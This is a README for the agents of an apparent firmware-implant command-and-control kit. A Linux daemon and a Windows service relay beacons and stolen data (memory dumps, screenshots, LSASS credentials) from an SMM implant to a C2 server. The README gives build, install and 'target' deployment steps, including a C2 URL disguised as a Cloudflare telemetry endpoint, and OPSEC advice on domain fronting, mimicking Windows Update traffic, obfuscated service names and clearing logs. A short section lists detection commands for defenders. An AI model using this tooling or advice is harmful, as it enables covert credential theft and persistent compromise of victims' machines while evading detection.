# C2 Agents - NVRAM/WMI Bridge Components

## Overview

This directory contains userspace agents that bridge firmware-level implants to the C2 server infrastructure. These agents handle beacon collection from NVRAM/ACPI and exfiltration of data to the Flask backend.

---

## Components

### **1. uefi_beacond** (Linux Daemon)

**Purpose**: Bridge NVRAM beacons from SMM implant to C2 server via HTTPS

**Architecture**:
```
┌─────────────────────────────────────────────────┐
│ ImplantSmm.efi (SMM - Ring -2)                 │
│ └─> Writes beacon to NVRAM variable            │
└─────────────────────────────────────────────────┘
                    ↓
┌─────────────────────────────────────────────────┐
│ uefi_beacond (Linux userspace daemon)          │
│ ├─> Polls /sys/firmware/efi/efivars/           │
│ ├─> Reads SmmBeacon-{GUID} variables           │
│ ├─> Encrypts with ChaCha20-Poly1305            │
│ └─> POSTs to C2 server via HTTPS               │
└─────────────────────────────────────────────────┘
                    ↓
┌─────────────────────────────────────────────────┐
│ Flask C2 Server (/api/beacons)                 │
│ └─> Records device status, issues commands     │
└─────────────────────────────────────────────────┘
```

**Features**:
- Polls NVRAM every 4-7 minutes (jittered)
- ChaCha20-Poly1305 encryption for beacon payloads
- HMAC-SHA256 signature verification
- TLS fingerprint mimicry (Windows Update)
- Systemd service with hardening
- Automatic device registration

**Beacon Format**:
```c
struct beacon_packet {
    uint32_t magic;          // 0x424E434E "BNCN"
    uint32_t tick_count;     // SMM timer ticks
    uint32_t uptime;         // Seconds since boot
    uint32_t spi_locked;     // SPI lock status
    uint8_t  reserved[32];   // Future use
    uint8_t  hash[16];       // SHA256 checksum
};
```

**Building**:
```bash
cd c2_server/agents
make
```

**Installation**:
```bash
sudo make install
sudo systemctl enable uefi_beacond
sudo systemctl start uefi_beacond
sudo systemctl status uefi_beacond
```

**Configuration**:
```bash
# Edit hardcoded values in uefi_beacond.c:
# - C2_SERVER_URL: Your C2 server endpoint
# - C2_SHARED_KEY: 32-byte shared key (use env var in production)

# Recommended: Use environment variables
export C2_SERVER_URL="https://c2.example.com/api/beacons"
export C2_SHARED_KEY="your-32-byte-hex-key-here"
```

**Logs**:
```bash
sudo journalctl -u uefi_beacond -f
```

---

### **2. wmi_collector** (Windows Service)

**Purpose**: Collect exfiltrated data from SMM via ACPI WMI interface

**Architecture**:
```
┌─────────────────────────────────────────────────┐
│ ImplantSmm.efi (SMM - Ring -2)                 │
│ └─> Writes data to ACPI WMI namespace          │
└─────────────────────────────────────────────────┘
                    ↓
┌─────────────────────────────────────────────────┐
│ wmi_collector.exe (Windows service)            │
│ ├─> Queries root\WMI namespace                 │
│ ├─> Reads SmmExfil_{GUID} classes              │
│ ├─> Encrypts with AES-256-GCM                  │
│ └─> POSTs to C2 server via HTTPS               │
└─────────────────────────────────────────────────┘
                    ↓
┌─────────────────────────────────────────────────┐
│ Flask C2 Server (/api/exfil)                   │
│ └─> Stores exfiltrated data in database        │
└─────────────────────────────────────────────────┘
```

**Features**:
- Queries WMI every 30 seconds
- Supports memory dumps, screenshots, credentials
- AES-256-GCM encryption
- Runs as Local System service
- Event log integration

**Exfil Data Types**:
- `0x01`: Memory dumps (64KB chunks)
- `0x02`: Screenshots (framebuffer capture)
- `0x03`: Credentials (LSASS memory)

**Building** (Windows with Visual Studio):
```cmd
cl /EHsc /MD wmi_collector.c /link wbemuuid.lib ole32.lib oleaut32.lib
```

**Installation**:
```cmd
wmi_collector.exe install
sc start WmiCollector
sc query WmiCollector
```

**Uninstallation**:
```cmd
sc stop WmiCollector
wmi_collector.exe uninstall
```

**Logs**:
Check Event Viewer → Windows Logs → Application → Source: WmiCollector

---

## Security Considerations

### **OPSEC Best Practices**

1. **Network Traffic**:
   - Use domain fronting or CDN for C2 communication
   - Mimic legitimate TLS fingerprints (Windows Update, Chrome)
   - Implement jitter (4-7 minute beacon intervals)
   - Use long-lived HTTPS connections

2. **Host Artifacts**:
   - Compile with stripped symbols (`strip uefi_beacond`)
   - Use obfuscated service names
   - Run from temporary directories
   - Clear systemd journal regularly

3. **Encryption**:
   - Rotate shared keys periodically
   - Use HSM for key storage in production
   - Implement forward secrecy (ECDHE)
   - Never hardcode keys (use environment variables)

### **Detection Methods** (for defenders)

1. **NVRAM Monitoring**:
```bash
# Monitor efivarfs access
auditctl -w /sys/firmware/efi/efivars -p wa -k uefi_access

# Check for suspicious variables
ls -la /sys/firmware/efi/efivars/ | grep -E "SmmBeacon|SysBiosCtrl"
```

2. **Process Monitoring**:
```bash
# Monitor processes accessing efivarfs
lsof | grep efivars

# Check for network connections from root processes
netstat -tnp | grep -E "443|8443"
```

3. **Network Detection**:
```bash
# Look for TLS fingerprint anomalies
tshark -i eth0 -Y "ssl.handshake" -T fields -e ssl.handshake.ciphersuite

# Check for unusual DNS queries
tcpdump -i eth0 -nn port 53
```

4. **WMI Monitoring** (Windows):
```powershell
# Monitor WMI namespace creation
Get-WmiObject -Namespace "root" -Class "__Namespace" | Where-Object {$_.Name -like "SmmExfil*"}

# Sysmon Event ID 19-21 (WMI events)
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -FilterXPath "*[System[(EventID=19 or EventID=20 or EventID=21)]]"
```

---

## Deployment Scenarios

### **Scenario 1: Linux Target**

```bash
# 1. Compile agent
make clean && make

# 2. Configure C2 URL
export C2_SERVER_URL="https://cdn.cloudflare.net/api/v1/telemetry"
export C2_SHARED_KEY="$(openssl rand -hex 32)"

# 3. Install service
sudo make install

# 4. Enable and start
sudo systemctl enable uefi_beacond
sudo systemctl start uefi_beacond

# 5. Verify operation
sudo journalctl -u uefi_beacond -f
```

### **Scenario 2: Windows Target**

```cmd
REM 1. Compile agent
cl /EHsc /MD wmi_collector.c /link wbemuuid.lib ole32.lib oleaut32.lib

REM 2. Install service
wmi_collector.exe install

REM 3. Configure (edit C2_SERVER_URL in source before compiling)

REM 4. Start service
sc start WmiCollector

REM 5. Verify operation
wevtutil qe Application /q:"*[System[Provider[@Name='WmiCollector']]]" /f:text /rd:true
```

---

## Troubleshooting

### **uefi_beacond Issues**

**Problem**: Daemon fails to start
```bash
# Check permissions
sudo ls -la /sys/firmware/efi/efivars

# Verify efivarfs is mounted
mount | grep efivarfs

# Check logs
sudo journalctl -u uefi_beacond -n 50 --no-pager
```

**Problem**: No beacons detected
```bash
# Manually check for beacon variables
sudo ls -la /sys/firmware/efi/efivars/ | grep SmmBeacon

# Test beacon creation (requires SMM implant active)
sudo ./utils/nvram_c2_client status
```

**Problem**: C2 connection fails
```bash
# Test connectivity
curl -v https://c2.example.com/api/beacons

# Check DNS resolution
dig c2.example.com

# Verify TLS certificate
openssl s_client -connect c2.example.com:443
```

### **wmi_collector Issues**

**Problem**: Service won't start
```cmd
REM Check service status
sc query WmiCollector

REM View event logs
wevtutil qe Application /q:"*[System[Provider[@Name='WmiCollector']]]" /f:text /rd:true

REM Run in foreground for debugging
wmi_collector.exe
```

**Problem**: No exfil data collected
```cmd
REM Check WMI namespaces
wmic /namespace:\\root\WMI path __Namespace get Name

REM Query for exfil classes
wmic /namespace:\\root\WMI class SmmExfil_* list brief
```

---

## Future Enhancements

- [ ] Implement domain fronting support
- [ ] Add HTTP/2 for reduced fingerprinting
- [ ] Support for multiple C2 channels (fallback)
- [ ] Encrypted configuration files
- [ ] Anti-forensics mode (memory-only operation)
- [ ] Tor/I2P support for anonymous C2
- [ ] Peer-to-peer mesh networking between implants
- [ ] Dead drop resolver (DNS/ICMP/social media)

---

## References

- [NVRAM C2 Protocol Specification](../docs/nvram_c2_protocol.md)
- [WMI Exfiltration Techniques](../docs/wmi_exfiltration.md)
- [OPSEC Guidelines](../docs/opsec_guidelines.md)
- [Flask C2 Backend API](../backend/README.md)
